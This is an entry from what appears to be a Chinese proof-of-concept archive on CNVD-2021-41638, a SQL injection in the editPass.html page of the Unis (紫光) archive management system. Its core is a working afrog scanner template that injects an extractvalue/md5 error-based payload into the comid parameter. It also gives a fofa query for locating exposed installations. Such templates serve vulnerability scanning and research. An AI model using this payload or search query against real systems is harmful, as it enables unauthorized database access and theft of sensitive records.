---
title: 'CNVD-2021-41638: 紫光档案管理系统 editPass.html SQL注入'
cve: ''
severity: 高危
type: ''
vendor: 紫光
product: 紫光档案管理系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/CNVD/2021/CNVD-2021-41638.yaml
biupoc_url: https://poc.biu.life/ti/-8Tg75fvjEQBSiGv5sY3RJop-L_M8EfSmFmRj7qCmsnv5sl7-Ksh7jpm26EUQGfgCqdPFI-S5ebsqK3nT9-FaUi3owQeVjnm4DMakluyrEbHNf2MiN85etEr_kM
references:
- https://ddpoc.com/DVB-2021-2786.html
- https://github.com/Threekiii/Awesome-POC
- https://cve.imfht.com/poc_detail/afff42f4b2327c0e31085bd2529eef86e6073e06
- https://blog.csdn.net/weixin_46801402/article/details/127993634
- https://github.com/xinyisleep/pocscan/blob/main/%E7%B4%AB%E5%85%89%E6%A1%A3%E6%A1%88%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20editPass.html%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E%20CNVD-2021-41638.py
- https://stack.chaitin.com/poc/detail/536
- https://github.com/emadshanab/goby-poc1/blob/goby-poc/ziguang_editPass.html_SQL_injection_CNVD_2021_41638.json
- https://www.ddosi.org/vulnerability-wiki/
---

# CNVD-2021-41638: 紫光档案管理系统 editPass.html SQL注入

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-8Tg75fvjEQBSiGv5sY3RJop-L_M8EfSmFmRj7qCmsnv5sl7-Ksh7jpm26EUQGfgCqdPFI-S5ebsqK3nT9-FaUi3owQeVjnm4DMakluyrEbHNf2MiN85etEr_kM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：紫光档案管理系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

紫光软件系统有限公司（以下简称“紫光软件”）是中国领先的行业解决方案和IT服务提供商。 紫光电子档案管理系统存在SQL注入漏洞。攻击者可利用漏洞获取数据库敏感信息fofa: app="紫光档案管理系统"

## PoC

```yaml
id: CNVD-2021-41638

info:
  name: 紫光档案管理系统 editPass.html SQL注入
  author: peiqi0
  severity: high
  verified: false
  description: |
    紫光软件系统有限公司（以下简称“紫光软件”）是中国领先的行业解决方案和IT服务提供商。 紫光电子档案管理系统存在SQL注入漏洞。攻击者可利用漏洞获取数据库敏感信息
    fofa: app="紫光档案管理系统"
  reference:
    - https://www.cnvd.org.cn/patchInfo/show/270651
  tags: cnvd,cnvd2021,sqli
  created: 2021/10/23

rules:
  r0:
    request:
      method: GET
      path: /login/Login/editPass.html?comid=extractvalue(1,concat(char(126),md5(1)))
    expression: response.body.bcontains(b'c4ca4238a0b923820dcc509a6f75849') && response.body.ibcontains(b'XPATH syntax error:')
expression: r0()
```

独立文件：[`pocs/2025/2025_cnvd-2021-41638-紫光档案管理系统-editpass-html-sql注入.yaml`](../../pocs/2025/2025_cnvd-2021-41638-紫光档案管理系统-editpass-html-sql注入.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/CNVD/2021/CNVD-2021-41638.yaml
- https://ddpoc.com/DVB-2021-2786.html
- https://github.com/Threekiii/Awesome-POC
- https://cve.imfht.com/poc_detail/afff42f4b2327c0e31085bd2529eef86e6073e06
- https://blog.csdn.net/weixin_46801402/article/details/127993634
- https://github.com/xinyisleep/pocscan/blob/main/%E7%B4%AB%E5%85%89%E6%A1%A3%E6%A1%88%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20editPass.html%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E%20CNVD-2021-41638.py
- https://stack.chaitin.com/poc/detail/536
- https://github.com/emadshanab/goby-poc1/blob/goby-poc/ziguang_editPass.html_SQL_injection_CNVD_2021_41638.json
- https://www.ddosi.org/vulnerability-wiki/
